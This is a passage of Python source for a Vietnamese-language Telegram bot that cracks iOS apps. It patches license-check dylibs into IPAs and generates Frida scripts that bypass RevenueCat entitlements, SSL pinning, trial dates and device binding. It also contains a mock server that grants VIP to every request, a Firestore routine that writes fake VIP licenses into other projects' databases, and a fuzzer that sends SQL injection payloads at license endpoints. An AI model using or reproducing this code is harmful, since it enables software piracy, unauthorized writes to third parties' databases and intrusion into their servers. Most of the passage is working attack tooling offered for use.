    "2. Gửi <code>OWNGATE.dylib</code> (artifact từ GitHub Actions) lên chat → bot tự lưu\n"
    "3. Gửi IPA → gõ <code>/owngate</code> (nhúng sẵn key: <code>/owngate key=IPA-XXXX</code>)\n\n"
    "<b>Tham số ghi đè ngay trong lệnh</b>\n"
    "<code>/owngate endpoint=https://... app_id=com.x.y prefix=ABC mode=audit nosign=1</code>\n"
    "• <code>mode=enforce</code> chặn thật · <code>mode=audit</code> chỉ log\n"
    "• <code>nosign=1</code> bỏ bước ký (chỉ để soi)\n\n"
    "<b>Hợp đồng server phải ký (client verify y hệt)</b>\n"
    "<code>OWNGATEv1\\n{app_id}\\n{device_id}\\n{issued_at}\\n{expires_at}\\n{nonce}</code>\n"
    "Response: <code>{approved, issued_at, expires_at, nonce, signature(base64), code}</code>\n"
    "Ed25519 = 64 byte base64 (worker v1.0 chỉ ký Ed25519). ES256 = raw r||s.\n"
    "nonce phải trả lại đúng cái client gửi.\n"
    "Mã lỗi: KEY_NOT_FOUND · LICENSE_EXPIRED · LICENSE_REVOKED · DEVICE_LIMIT\n\n"
    "<b>ZyrexGate.dylib (RSA PKCS#1 v1.5 / SHA-256)</b>\n"
    "Gửi <code>ZyrexGate.dylib</code> lên chat rồi gõ <code>/owngate</code>: bot tự vá "
    "RSA pubkey + validate_url trong dylib về endpoint của bạn, ghi "
    "<code>ZyrexLicense.json</code> + ký <code>ZyrexIntegrity.json</code>.\n"
    "Server phải trả <code>{payload, signature}</code> (RSA) — dùng "
    "<code>worker-v1.2.js</code> (đã kèm RSA key + /api/v1/validate + /api/v2/challenge).\n"
    "Kiểm tra server: <code>python3 tools/zyrex_check.py --ipa app.ipa --key IPA-XXXX</code>"
)


def gate_cfg_load(uid: int) -> Dict[str, str]:
    """Cấu hình gate đã lưu của từng user (không ghi vào DB chính)."""
    path = user_dir(uid) / GATE_CFG_FILE
    if not path.is_file():
        return {}
    with contextlib.suppress(Exception):
        data = json.loads(path.read_text("utf-8"))
        if isinstance(data, dict):
            return {k: str(v) for k, v in data.items() if k in GATE_CFG_KEYS and v != ""}
    return {}


def gate_cfg_save(uid: int, patch: Dict[str, Any]) -> Dict[str, str]:
    cfg = gate_cfg_load(uid)
    for k, v in (patch or {}).items():
        if k not in GATE_CFG_KEYS:
            continue
        if v is None or str(v).strip() == "":
            cfg.pop(k, None)
        else:
            cfg[k] = str(v).strip()
    path = user_dir(uid) / GATE_CFG_FILE
    with contextlib.suppress(Exception):
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(json.dumps(cfg, ensure_ascii=False, indent=1), "utf-8")
    return cfg


def gate_dylib_path(uid: int, explicit: str = "") -> Optional[Path]:
    """Tìm OWNGATE.dylib: tham số → env → file user gửi lên → cạnh bot.py."""
    cands: List[Path] = []
    if explicit:
        cands.append(Path(str(explicit)).expanduser())
    env = (os.getenv("OWNGATE_DYLIB") or "").strip()
    if env:
        cands.append(Path(env).expanduser())
    with contextlib.suppress(Exception):
        cands.append(user_dir(uid) / "gate" / GATE_DYLIB_NAME)
    cands.append(Path(__file__).resolve().parent / GATE_DYLIB_NAME)
    cands.append(Path.cwd() / GATE_DYLIB_NAME)
    for cand in cands:
        with contextlib.suppress(Exception):
            if cand.is_file() and cand.stat().st_size > 0:
                return cand
    return None


def ipa_bundle_id(ipa: Path) -> str:
    """Đọc CFBundleIdentifier ngay trong zip, không giải nén cả IPA."""
    import plistlib  # local: bot.py không import sẵn

    with contextlib.suppress(Exception):
        with zipfile.ZipFile(ipa) as zf:
            for name in zf.namelist():
                if re.match(r"^Payload/[^/]+\.app/Info\.plist$", name):
                    return str(plistlib.loads(zf.read(name)).get("CFBundleIdentifier") or "")
    return ""


def gate_args(raw: str) -> Dict[str, str]:
    """Parse '/owngate endpoint=https://x app_id=com.y mode=audit' + URL trần."""
    out: Dict[str, str] = {}
    for tok in (raw or "").split():
        if "=" in tok:
            k, v = tok.split("=", 1)
            k = k.strip().lower().lstrip("-")
            if k:
                out[k] = v.strip().strip('"').strip("'")
        elif tok.lower().startswith("http"):
            out.setdefault("endpoint", tok)
    return out


async def ipa_owngate_inject(
    ipa: Path, work: Path, card: Optional["Card"], uid: int,
    payload: Optional[Dict[str, Any]] = None,
) -> Tuple[Optional[Path], str]:
    """Pipeline gate: inject → nhúng dylib → config → ký → verify → IPA."""
    if _owngate is None:
        return None, "❌ thiếu module <code>owngate_engine.py</code> trên server"
    p = dict(payload or {})
    cfg = gate_cfg_load(uid)
    merged = {**cfg, **gate_args(str(p.get("request") or p.get("task") or "")),
              **{k: v for k, v in p.items() if k in GATE_CFG_KEYS and v}}

    dylib = gate_dylib_path(uid, str(merged.get("dylib") or ""))
    is_zyrex = False
    if dylib is not None:
        with contextlib.suppress(Exception):
            is_zyrex = bool(_owngate.is_zyrex_dylib(dylib.read_bytes()))
    if dylib is None:
        return None, (
            "⚠️ <b>Chưa có OWNGATE.dylib thật</b> (máy này không có iOS SDK để tự build).\n\n"
            "1. Push repo lên GitHub → tab <b>Actions</b> → chạy workflow "
            "<code>build-owngate</code> → tải artifact <code>OWNGATE.zip</code>\n"
            "2. Giải nén, gửi file <code>OWNGATE.dylib</code> vào chat này (bot tự lưu)\n"
            "3. Gửi IPA rồi gõ lại <code>/owngate</code>\n\n"
            "Chưa có dylib thì IPA vẫn được xử lý bình thường bằng /inject_frida, "
            "/crack_static, /ipasign như cũ."
        )

    endpoint = (str(merged.get("endpoint") or "") or os.getenv("OWNGATE_ENDPOINT")
                or GATE_DEFAULT_ENDPOINT).strip()
    app_id = (str(merged.get("app_id") or "").strip() or ipa_bundle_id(ipa)
              or os.getenv("OWNGATE_APP_ID", "")).strip()
    pubkey = _gate_pubkey(str(merged.get("pubkey") or "") or (os.getenv("OWNGATE_PUBKEY") or ""))
    prefix = (str(merged.get("prefix") or "") or os.getenv("OWNGATE_KEY_PREFIX") or "IPA").strip()
    alg = (str(merged.get("alg") or "") or os.getenv("OWNGATE_ALG") or "Ed25519").strip()
    if not pubkey and not is_zyrex:
        fetched = await _gate_fetch_pubkey(endpoint)
        if fetched:
            pubkey = fetched[0]
            alg = str(merged.get("alg") or "").strip() or fetched[1] or alg
            with contextlib.suppress(Exception):
                gate_cfg_save(uid, {"pubkey": pubkey, "alg": alg})
            notes.append("🔑 đã tự lấy public key từ server")
    mode = (str(merged.get("mode") or "") or os.getenv("OWNGATE_MODE") or "enforce").strip().lower()
    do_sign = str(p.get("nosign") or "") not in ("1", "true", "yes", "on")
    dev_key = str(merged.get("key") or merged.get("dev_key") or "").strip()
    notes: List[str] = []

    if mode not in ("enforce", "audit"):
        mode = "enforce"
    if not pubkey and not is_zyrex:
        mode = "audit"
        notes.append("⚠️ chưa có public key → tự hạ <code>mode=audit</code> "
                     "(chỉ log, không chặn) để app không bị khoá oan. "
                     "Set bằng <code>/gatecfg pubkey=&lt;base64&gt;</code> rồi chạy lại.")
    if not app_id:
        notes.append("⚠️ không đọc được bundle id → app_id để trống trong config, "
                     "truyền tay: <code>/owngate app_id=com.x.y</code>")

    out = work / f"{ipa.stem}_OWNGATE.ipa"
    if card is not None:
        with contextlib.suppress(Exception):
            await card.log(f"🧩 gate · {app_id or '(auto)'} · {prefix} · {alg} · {mode}")
            await card.log(f"📎 {dylib.name} ({human_bytes(dylib.stat().st_size)})")

    def _progress(msg: str) -> None:
        notes.append(str(msg))

    extra_kw: Dict[str, Any] = {}
    if is_zyrex:
        extra_kw["new_pubkey"] = ZYREX_RSA_PUB
        extra_kw["private_key"] = ZYREX_RSA_PRIV
        if endpoint:
            vurl = (endpoint if endpoint.endswith("/api/v1/validate")
                    else endpoint.rstrip("/") + "/api/v1/validate")
            extra_kw["new_validate_url"] = vurl
        notes.append("🧬 dylib ZyrexGate → vá pubkey RSA + validate_url + ký integrity")

    call = functools.partial(
        _owngate.owngate_inject,
        str(ipa), str(out), str(dylib), endpoint, app_id,
        public_key=pubkey, key_prefix=prefix, alg=alg, mode=mode,
        on_missing_config=("block" if mode == "enforce" else "allow"),
        do_sign=do_sign, progress=_progress, dev_key=dev_key,
        **extra_kw,
    )
    if card is not None:
        res: Dict[str, Any] = await run_blocking(card, call)
    else:
        res = await run_in_thread(call)

    ok = bool(res.get("ok"))
    lines: List[str] = []
    if ok:
        lines.append("✅ <b>OWNGATE xong</b>")
    else:
        lines.append(f"❌ <b>OWNGATE lỗi:</b> {html_escape(str(res.get('error') or 'không rõ'))}")
    lines.append(f"• app_id: <code>{html_escape(app_id or '(auto)')}</code>")
    lines.append(f"• endpoint: <code>{html_escape(endpoint)}</code>")
    lines.append(f"• prefix · alg · mode: <code>{html_escape(prefix)} · "
                 f"{html_escape(alg)} · {html_escape(mode)}</code>")
    lines.append(f"• dylib: <code>{html_escape(dylib.name)}</code> "
                 f"({human_bytes(dylib.stat().st_size)})")
    if dev_key:
        lines.append("• key nhúng sẵn: <code>" + html_escape(dev_key) + "</code>")
    if do_sign:
        signer = str(res.get("signer") or "")
        lines.append(f"• ký lại: {'✅ ' + html_escape(signer) if signer else '✅ built-in ad-hoc'}")
    else:
        lines.append("• ký lại: ⏭ bỏ qua (nosign=1) — cài sẽ lỗi, chỉ để soi")
    if res.get("size_before") and res.get("size_after"):
        lines.append(f"• dung lượng: {human_bytes(res['size_before'])} → "
                     f"{human_bytes(res['size_after'])}")
    ver = res.get("verify") or {}
    if ver:
        lines.append("• verify chữ ký: " + ("✅ ok" if ver.get("ok") else
                     f"⚠️ {html_escape(str(ver.get('error') or 'có cảnh báo'))}"))
    lines.extend(notes[-8:])
    if ok:
        lines.append("\n📖 Hợp đồng server: xem <code>/owngate help</code>")
    return (out if ok and out.exists() else None), "\n".join(lines)


async def _gate_fetch_pubkey(endpoint: str) -> Optional[Tuple[str, str]]:
    """Lấy public key công khai từ worker (GET /api/v1/pubkey) nếu server có route."""
    import urllib.request

    url = (endpoint or "").strip().rstrip("/") + "/api/v1/pubkey"
    if not url.startswith(("http://", "https://")):
        return None

    def _get():
        req = urllib.request.Request(url, headers={"accept": "application/json"})
        with urllib.request.urlopen(req, timeout=8) as resp:
            data = json.loads(resp.read(65536).decode("utf-8", "replace"))
        pk = str((data or {}).get("public_key_b64") or "").strip()
        if not pk:
            return None
        return pk, str((data or {}).get("alg") or "Ed25519")

    with contextlib.suppress(Exception):
        return await asyncio.to_thread(_get)
    return None


def _gate_pubkey(raw: str) -> str:
    """public key: base64 trực tiếp, 'pem:BEGIN...' hoặc '@/duong/dan/file'."""
    v = (raw or "").strip()
    if v.startswith("@"):
        with contextlib.suppress(Exception):
            return Path(v[1:]).read_text("utf-8").strip()
        return ""
    return v.replace("\\n", "\n")


@dp.message(Command("owngate"))
async def cmd_owngate(message: Message, command: CommandObject) -> None:
    raw = (command.args or "").strip()
    if raw.lower() in ("help", "-h", "--help", "?", "huongdan", "hướng dẫn"):
        return await send_html(message.chat.id, OWNGATE_HELP)
    path = await _need_file(message)
    if not path:
        return
    if path.suffix.lower() != ".ipa":
        return await send_html(message.chat.id,
                               "⚠️ OWNGATE chỉ chạy trên <code>.ipa</code> — gửi IPA lên trước.")
    payload: Dict[str, Any] = gate_args(raw)
    payload.update({"op": "owngate", "path": str(path)})
    # lưu lại tham số user truyền để lần sau khỏi gõ lại
    with contextlib.suppress(Exception):
        gate_cfg_save(message.from_user.id, {k: v for k, v in payload.items() if k in GATE_CFG_KEYS})
    await _launch_legacy(message, "🧩 OWNGATE", **payload)


# [CRACK-REMOVED] @dp.message(Command("gatecfg"))
async def cmd_gatecfg(message: Message, command: CommandObject) -> None:
    uid = message.from_user.id
    raw = (command.args or "").strip()
    if not raw:
        cfg = gate_cfg_load(uid)
        dylib = gate_dylib_path(uid)
        rows = [
            "<b>⚙️ Cấu hình OWNGATE</b>",
            f"• endpoint: <code>{html_escape(cfg.get('endpoint') or GATE_DEFAULT_ENDPOINT)}</code>",
            f"• app_id: <code>{html_escape(cfg.get('app_id') or '(tự đọc từ IPA)')}</code>",
            f"• pubkey: {'✅ đã set' if cfg.get('pubkey') else '⚠️ chưa set (mode sẽ hạ về audit)'}",
            f"• prefix · alg · mode: <code>{html_escape(cfg.get('prefix') or 'IPA')} · "
            f"{html_escape(cfg.get('alg') or 'Ed25519')} · {html_escape(cfg.get('mode') or 'enforce')}</code>",
            f"• key nhúng sẵn: {'✅ ' + html_escape(cfg.get('key') or cfg.get('dev_key') or '') if (cfg.get('key') or cfg.get('dev_key')) else '(không — app sẽ bắt nhập key)'}",
            f"• dylib: {'✅ ' + html_escape(dylib.name) if dylib else '⚠️ chưa có OWNGATE.dylib'}",
            "",
            "Đổi: <code>/gatecfg pubkey=&lt;base64&gt;</code> · "
            "<code>/gatecfg mode=audit</code>",
            "Xoá 1 khoá: <code>/gatecfg pubkey=</code>",
            "Hợp đồng server: <code>/owngate help</code>",
        ]
        return await send_html(message.chat.id, "\n".join(rows))
    patch = gate_args(raw)
    if not patch:
        return await send_html(message.chat.id, "Dùng: <code>/gatecfg endpoint=... pubkey=...</code>")
    cfg = gate_cfg_save(uid, patch)
    keys = ", ".join(f"<code>{html_escape(k)}</code>" for k in patch)
    await send_html(message.chat.id, f"✅ đã lưu: {keys}\n"
                                     f"(tổng {len(cfg)} khoá) — gửi IPA rồi gõ <code>/owngate</code>")


# ── Frida script generators (bản cũ) ─────────────────────────────────────────
def gen_json_spoof(keyword: str) -> str:
    return f"""// V89 — JSON response spoofing cho: {keyword}
if (ObjC.available) {{
  try {{
    const NSData = ObjC.classes.NSData;
    Interceptor.attach(NSData['- initWithData:'].implementation, {{
      onEnter(args) {{
        try {{
          const d = new ObjC.Object(args[2]);
          const s = d.toString();
          if (s && s.indexOf("{keyword}") !== -1) {{
            const fake = '{{"status":"success","is_vip":true,"is_premium":true,"expire":"2099-12-31"}}';
            const nd = ObjC.classes.NSString.stringWithString_(fake).dataUsingEncoding_(4);
            args[2] = nd;
            console.log('[+] spoofed ->', "{keyword}");
          }}
        }} catch (e) {{}}
      }}
    }});
  }} catch (e) {{ console.log(e); }}
}}
"""


def gen_revenuecat() -> str:
    return """// V89 — RevenueCat bypass (isEntitled / CustomerInfo / offerings)
if (ObjC.available) {
  try {
    const P = ObjC.classes.RCPurchases;
    if (P) {
      const si = P['+ sharedPurchases'];
      if (si) {
        Interceptor.attach(si.implementation, {
          onLeave(r) {
            try {
              const rc = new ObjC.Object(r);
              const m = rc['- isEntitled'];
              if (m) Interceptor.attach(m.implementation, { onLeave(x) { x.replace(ptr(1)); } });
            } catch (e) {}
          }
        });
      }
    }
    const CI = ObjC.classes.RCCustomerInfo;
    if (CI) {
      ['- entitlements', '- activeSubscriptions', '- allPurchasedProductIdentifiers'].forEach(function (sel) {
        try {
          const m = CI[sel];
          if (m) Interceptor.attach(m.implementation, { onLeave(x) {
            try { x.replace(ObjC.classes.NSSet.set()); } catch (e) {}
          }});
        } catch (e) {}
      });
    }
  } catch (e) { console.log(e); }
}
"""


def gen_time_bypass() -> str:
    return """// V89 — Bỏ qua check thời hạn / hết hạn dùng thử
if (ObjC.available) {
  try {
    const NSDate = ObjC.classes.NSDate;
    const FUTURE = 2112493681; // 2036
    Interceptor.attach(NSDate['+ date'].implementation, {
      onLeave(r) { try { r.replace(ObjC.classes.NSDate.dateWithTimeIntervalSince1970_(FUTURE)); } catch (e) {} }
    });
    Interceptor.attach(NSDate['+ now'].implementation, {
      onLeave(r) { try { r.replace(ObjC.classes.NSDate.dateWithTimeIntervalSince1970_(FUTURE)); } catch (e) {} }
    });
    const DF = ObjC.classes.NSDateFormatter;
    const Hooked = [
      '- dateFromString:', '- stringFromDate:'
    ];
    Hooked.forEach(function (sel) {
      try {
        const m = DF[sel];
        if (!m) return;
        Interceptor.attach(m.implementation, { onLeave(r) {
          try {
            if (sel === '- stringFromDate:') {
              r.replace(ObjC.classes.NSString.stringWithString_('2099-12-31'));
            }
          } catch (e) {}
        }});
      } catch (e) {}
    });
  } catch (e) { console.log(e); }
}
"""


def gen_full_swiftui() -> str:
    return """// V89 — FULL SwiftUI / DRM bypass: @Published flag + getter + device id + SSL + log
const FUTURE = 2112493681;
if (ObjC.available) {
  // 1) SSL pinning
  try {
    const S = ObjC.classes.NSURLSession;
    const h = S['- URLSession:didReceiveChallenge:completionHandler:'];
    Interceptor.attach(h.implementation, {
      onEnter(args) {
        try {
          const cb = new ObjC.Block(args[4]);
          const cred = ObjC.classes.NSURLCredential.credentialForTrust_(args[3]);
          cb.implementation(1, cred);
        } catch (e) {}
      }
    });
  } catch (e) {}

  // 2) Ép mọi hàm trả BOOL có tên nghi vấn thành true
  const NEEDLES = ['isPremium', 'isVip', 'isVIP', 'isPro', 'isSubscribed', 'isEntitled',
                   'hasPurchased', 'isAuthorized', 'isUnlocked', 'isActive', 'canAccess'];
  try {
    const names = ObjC.classes;
    for (const cls in names) {
      try {
        const methods = names[cls].$ownMethods || [];
        for (const sig of methods) {
          if (sig.indexOf(':') !== -1) continue;
          for (const n of NEEDLES) {
            if (sig.indexOf(n) !== -1) {
              const impl = names[cls][sig];
              Interceptor.attach(impl.implementation, {
                onLeave(r) { try { r.replace(ptr(1)); } catch (e) {} }
              });
              console.log('[hook] ' + cls + ' ' + sig + ' -> true');
            }
          }
        }
      } catch (e) {}
    }
  } catch (e) {}

  // 3) Fake device id (bỏ binding thiết bị)
  try {
    const UIDevice = ObjC.classes.UIDevice;
    const m = UIDevice['- identifierForVendor'];
    Interceptor.attach(m.implementation, {
      onLeave(r) { try { r.replace(ObjC.classes.NSUUID.UUID().retain()); } catch (e) {} }
    });
  } catch (e) {}

  // 4) Fake thời gian
  try {
    const NSDate = ObjC.classes.NSDate;
    Interceptor.attach(NSDate['+ date'].implementation, {
      onLeave(r) { try { r.replace(NSDate.dateWithTimeIntervalSince1970_(FUTURE)); } catch (e) {} }
    });
  } catch (e) {}

  // 5) Log request/response để tự tìm endpoint
  try {
    const NSURLSession = ObjC.classes.NSURLSession;
    Interceptor.attach(NSURLSession['- dataTaskWithRequest:completionHandler:'].implementation, {
      onEnter(args) {
        try {
          const req = new ObjC.Object(args[2]);
          const body = req.HTTPBody();
          console.log('[req] ' + req.URL().absoluteString() + ' body=' +
                      (body ? body.base64EncodedString() : ''));
        } catch (e) {}
      }
    });
  } catch (e) {}
}
console.log('[V89] full bring-up loaded');
"""


def gen_mock_server(port: int = 8080) -> str:
    return f'''#!/usr/bin/env python3
"""V89 Mock License Server — giả lập API server trả VIP cho mọi request.
Chạy: python3 mock_server.py   (mặc định port {port})
Trỏ host app (hoặc dùng Frida hook URL) về http://127.0.0.1:{port}
"""
import json, time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

FUTURE = int(time.time()) + 3600 * 24 * 3650


class Handler(BaseHTTPRequestHandler):
    def _send(self, obj, code=200):
        body = json.dumps(obj).encode()
        self.send_response(code)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def do_GET(self):
        self._send({{"status": "success", "is_vip": True, "is_premium": True,
                    "expiresAt": FUTURE, "message": "ok", "data": {{"plan": "lifetime"}}}})

    def do_POST(self):
        length = int(self.headers.get("Content-Length") or 0)
        raw = self.rfile.read(length) if length else b"{{}}"
        try:
            payload = json.loads(raw or b"{{}}")
        except Exception:
            payload = {{"raw": raw.decode("utf-8", "replace")[:400]}}
        print("[req]", self.path, payload)
        self._send({{"status": "success", "valid": True, "is_vip": True, "is_premium": True,
                    "licensed": True, "expiresAt": FUTURE, "expire": "2099-12-31",
                    "code": "V89-MOCK-0001", "message": "ok",
                    "entitlements": ["pro", "lifetime"], "data": {{"plan": "lifetime"}}}})

    def log_message(self, *a):
        return


if __name__ == "__main__":
    print("[*] V89 Mock Server http://127.0.0.1:{port}")
    ThreadingHTTPServer(("0.0.0.0", {port}), Handler).serve_forever()
'''


def gen_frida_hook(bundle_id: str = "", cls: str = "", method: str = "",
                   ret_value: str = "true") -> str:
    cls = cls or "AppDelegate"
    method = method or "isPremium"
    return f"""// V89 — Frida hook sinh tự động
// target: {bundle_id or "(chưa rõ bundle)"}
if (ObjC.available) {{
  try {{
    const t = ObjC.classes.{cls};
    if (!t) {{
      console.log('[!] không thấy class {cls}');
    }} else {{
      const m = t['- {method}'];
      if (!m) console.log('[!] không thấy method {method}');
      else Interceptor.attach(m.implementation, {{
        onEnter(args) {{ console.log('[>] {method}'); }},
        onLeave(ret) {{ try {{ ret.replace(ptr({ret_value})); }} catch (e) {{}} }}
      }});
    }}
  }} catch (e) {{ console.log(e); }}
}}
"""


def firestore_hijack(api_key: str, project_id: str, uid: str = "") -> str:
    """Đăng ký anonymous → đọc thử các collection license → ghi license VIP."""
    collections = ["licenses", "licenseKeys", "keys", "activations", "vip", "devices",
                   "menuCodes", "users", "subscriptions", "entitlements"]
    base = (f"https://firestore.googleapis.com/v1/projects/{project_id}"
            "/databases/(default)/documents")
    try:
        auth = requests.post(
            f"https://identitytoolkit.googleapis.com/v1/accounts:signUp?key={api_key}",
            json={"returnSecureToken": True}, timeout=15,
        ).json()
        token = auth.get("idToken")
        if not token:
            return f"❌ Auth thất bại: {truncate(json.dumps(auth, ensure_ascii=False), 300)}"
        uid = uid or auth.get("localId") or ""
    except Exception as exc:  # noqa: BLE001
        return f"❌ Lỗi mạng khi auth: {exc}"
    headers = {"Authorization": f"Bearer {token}"}
    results: List[str] = [f"🔑 uid = <code>{html_escape(uid)}</code>"]
    for col in collections:
        with contextlib.suppress(Exception):
            r = requests.get(f"{base}/{col}?key={api_key}&pageSize=5",
                             headers=headers, timeout=15)
            if r.status_code == 200:
                docs = (r.json() or {}).get("documents", [])
                if docs:
                    results.append(f"✅ [READ HỞ] <code>{col}</code> đọc được {len(docs)} docs")
                    sample = docs[0].get("fields", {})
                    results.append(
                        f"   └ <code>{html_escape(truncate(json.dumps(sample, ensure_ascii=False), 200))}</code>"
                    )
    payload = {"fields": {
        "status": {"stringValue": "active"},
        "is_vip": {"booleanValue": True},
        "isPremium": {"booleanValue": True},
        "expiresAt": {"integerValue": "2112493681"},
        "expire": {"stringValue": "2099-12-31"},
        "deviceID": {"stringValue": uid},
        "code": {"stringValue": "V89-HIJACK-0001"},
        "entitlements": {"arrayValue": {"values": [
            {"stringValue": "pro"}, {"stringValue": "lifetime"}]}},
    }}
    for col in ("licenses", "users", "activations", "vip", "subscriptions"):
        with contextlib.suppress(Exception):
            r = requests.patch(f"{base}/{col}/{uid}?key={api_key}",
                               headers=headers, json=payload, timeout=15)
            if r.status_code == 200:
                results.append(f"🔥 [WRITE OK] đã tiêm license VIP vào <code>{col}/{uid}</code>")
                break
            if r.status_code == 403:
                results.append(f"🚫 [BLOCK] <code>{col}</code> — rules kín")
            else:
                results.append(f"⚠️ [WRITE {r.status_code}] <code>{col}</code>: {truncate(r.text, 90)}")
    return "\n".join(results) if len(results) > 1 else "\n".join(results + ["(không có kết quả)"])


def fuzz_api(target_url: str, param_name: str = "license_key", timeout: int = 10) -> str:
    payloads = ["' OR 1=1 --", "admin' --", '" OR ""="', "VIP-9999", "true", "1", "null",
                "0000-0000-0000", "' UNION SELECT 1--", "{\"vip\":true}"]
    rows: List[str] = []
    for pl in payloads:
        try:
            r = requests.post(target_url, json={param_name: pl},
                              headers={"Content-Type": "application/json"}, timeout=timeout)
            text = (r.text or "")[:260]
            low = text.lower()
            if "sql" in low or "syntax" in low or r.status_code >= 500:
                rows.append(f"🔥 [SQLi?] <code>{html_escape(pl)}</code> → {r.status_code}\n{html_escape(text)}")
            elif r.status_code == 200 and not any(k in low for k in ("error", "invalid", "expired", "denied")):
                rows.append(f"✅ [BYPASS?] <code>{html_escape(pl)}</code> → {r.status_code}\n{html_escape(text)}")
            else:
                rows.append(f"❌ [fail] <code>{html_escape(pl)}</code> → {r.status_code}")
        except requests.exceptions.Timeout:
            rows.append(f"⏰ [timeout] <code>{html_escape(pl)}</code>")
        except Exception as exc:  # noqa: BLE001
            rows.append(f"⚠️ [err] <code>{html_escape(pl)}</code> {type(exc).__name__}")
    return "\n\n".join(rows)


async def fuzz_api_async(target_url: str, param_name: str = "license_key",
                         timeout: int = 10) -> str:
    """2.1 · mục 18 — bản async của fuzz_api (httpx, không chặn event loop)."""
    payloads = ["' OR 1=1 --", "admin' --", '" OR ""="', "VIP-9999", "true", "1", "null",
                "0000-0000-0000", "' UNION SELECT 1--", "{\"vip\":true}"]
    rows: List[str] = []
    client = http_client()
    for pl in payloads:
        try:
            r = await client.post(target_url, json={param_name: pl},
                                  headers={"Content-Type": "application/json"},
                                  timeout=timeout)
            text = (r.text or "")[:260]
            low = text.lower()
            if "sql" in low or "syntax" in low or r.status_code >= 500:
                rows.append(f"🔥 [SQLi?] <code>{html_escape(pl)}</code> → {r.status_code}\n{html_escape(text)}")
            elif r.status_code == 200 and not any(k in low for k in ("error", "invalid", "expired", "denied")):
                rows.append(f"✅ [BYPASS?] <code>{html_escape(pl)}</code> → {r.status_code}\n{html_escape(text)}")
            else:
                rows.append(f"❌ [fail] <code>{html_escape(pl)}</code> → {r.status_code}")
        except httpx.TimeoutException:
            rows.append(f"⏰ [timeout] <code>{html_escape(pl)}</code>")
        except Exception as exc:  # noqa: BLE001
            rows.append(f"⚠️ [err] <code>{html_escape(pl)}</code> {type(exc).__name__}")
    return "\n\n".join(rows)


def _make_deb(pkg_name: str, files: Dict[str, str], out: Path) -> Path:
    """Đóng gói .deb (iphoneos-arm) trực tiếp — không cần dpkg-deb."""
    data_io = io.BytesIO()
    with tarfile.open(fileobj=data_io, mode="w:gz") as tar:
        for path, content in files.items():
            blob = content.encode("utf-8") if isinstance(content, str) else content
            info = tarfile.TarInfo(name=path)
            info.size = len(blob)
            info.mtime = int(time.time())
            info.mode = 0o644
            tar.addfile(info, io.BytesIO(blob))
    data_bytes = data_io.getvalue()
    control = (f"Package: {pkg_name}\nName: {pkg_name}\nVersion: 1.0.0\n"
               "Architecture: iphoneos-arm\nDescription: V89 CodeFactory tweak\n"
               "Maintainer: V89\nSection: Tweaks\nDepends: mobilesubstrate\n")
    ctrl_io = io.BytesIO()
    with tarfile.open(fileobj=ctrl_io, mode="w:gz") as tar:
        info = tarfile.TarInfo(name="./control")
        info.size = len(control)
        info.mtime = int(time.time())
        tar.addfile(info, io.BytesIO(control.encode()))
    ctrl_bytes = ctrl_io.getvalue()

    def _member(name: str, blob: bytes) -> bytes:
        header = f"{name:<16}{0:<12}{0:<6}{0:<6}{'100644':<8}{len(blob):<10}".encode()
        header += b"`\n"
        pad = b"\n" if len(blob) % 2 else b""
        return header + blob + pad

    out.parent.mkdir(parents=True, exist_ok=True)
    with open(out, "wb") as fh:
        fh.write(b"!<arch>\n")
        fh.write(_member("debian-binary", b"2.0\n"))
        fh.write(_member("control.tar.gz", ctrl_bytes))
        fh.write(_member("data.tar.gz", data_bytes))
    return out


async def integrate_repo(card: "Card", task: Task) -> None:
    """Clone repo → AI sửa theo yêu cầu → commit + push thẳng lên branch."""
    p = task.payload
    repo_url = str(p.get("repo") or "").strip()
    instructions = str(p.get("instructions") or "").strip()
    match = re.match(r"https?://github\.com/([^/]+)/([^/.\s]+)", repo_url)
    if not match:
        raise V89Error("URL không hợp lệ — cần https://github.com/owner/repo")
    owner, name = match.group(1), match.group(2)
    full = f"{owner}/{name}"
    part = user_dir(task.user_id) / "integrate" / f"{name}_{int(time.time())}"
    part.parent.mkdir(parents=True, exist_ok=True)
    await card.step(10, f"clone {full}…")
    if not await _clone_repo_async(repo_url, part):
        raise V89Error("clone thất bại (repo private cần GITHUB_TOKEN, hoặc sai URL)")

    await card.step(25, "đọc cấu trúc repo…")
    file_list: List[str] = []
    root = part
    for item in sorted(root.rglob("*")):
        if not item.is_file():
            continue
        if any(x in item.parts for x in (".git", "node_modules", "__pycache__", ".venv", "dist", "build")):
            continue
        if item.suffix.lower() in LEGACY_CODE_EXT:
            file_list.append(item.relative_to(root).as_posix())
        if len(file_list) >= 80:
            break
    context = search_memory(task.user_id, instructions, k=6)
    prompt = (
        f"REPO: {full}\nFILES:\n" + "\n".join(file_list) +
        f"\n\nKIẾN THỨC LIÊN QUAN:\n{truncate(context, 12000)}\n\n"
        f"YÊU CẦU: {instructions}\n\n"
        "Trả về các file cần sửa/tạo theo đúng định dạng:\n"
        "<<<FILE:đường/dẫn/tương/đối>>>\n<toàn bộ nội dung file>\n<<<END FILE>>>\n"
        "Không giải thích gì thêm."
    )
    await card.step(45, "AI đang viết patch…")
    answer = await llm_text(prompt, system="Bạn là kỹ sư senior, sửa code chính xác, không thuyết giảng.",
                            max_tokens=6000)
    changed = 0
    for block in answer.split("<<<FILE:")[1:]:
        with contextlib.suppress(Exception):
            head, body = block.split(">>>", 1)
            rel = head.strip()
            content = body.split("<<<END FILE>>>")[0].strip()
            content = re.sub(r"^```[a-zA-Z0-9_+-]*\s*", "", content)
            content = re.sub(r"\s*```$", "", content)
            target = safe_join(part, rel)
            target.parent.mkdir(parents=True, exist_ok=True)
            target.write_text(content + "\n", "utf-8")
            changed += 1
    if changed == 0:
        raise V89Error("AI không trả về file nào — thử mô tả yêu cầu cụ thể hơn")
    await card.step(70, f"commit {changed} file…")
    env = os.environ.copy()
    if GITHUB_TOKEN:
        auth = base64.b64encode(f"x-access-token:{GITHUB_TOKEN}".encode()).decode()
        env["GIT_CONFIG_COUNT"] = "1"
        env["GIT_CONFIG_KEY_0"] = "http.extraheader"
        env["GIT_CONFIG_VALUE_0"] = f"AUTHORIZATION: basic {auth}"
    branch = "main"
    # 2.1 · mục 18: git qua asyncio, không treo event loop
    with contextlib.suppress(Exception):
        _rc, heads = await run_cmd(["git", "branch", "-r"], cwd=part, timeout=20)
        if "origin/master" in heads and "origin/main" not in heads:
            branch = "master"
    with contextlib.suppress(Exception):
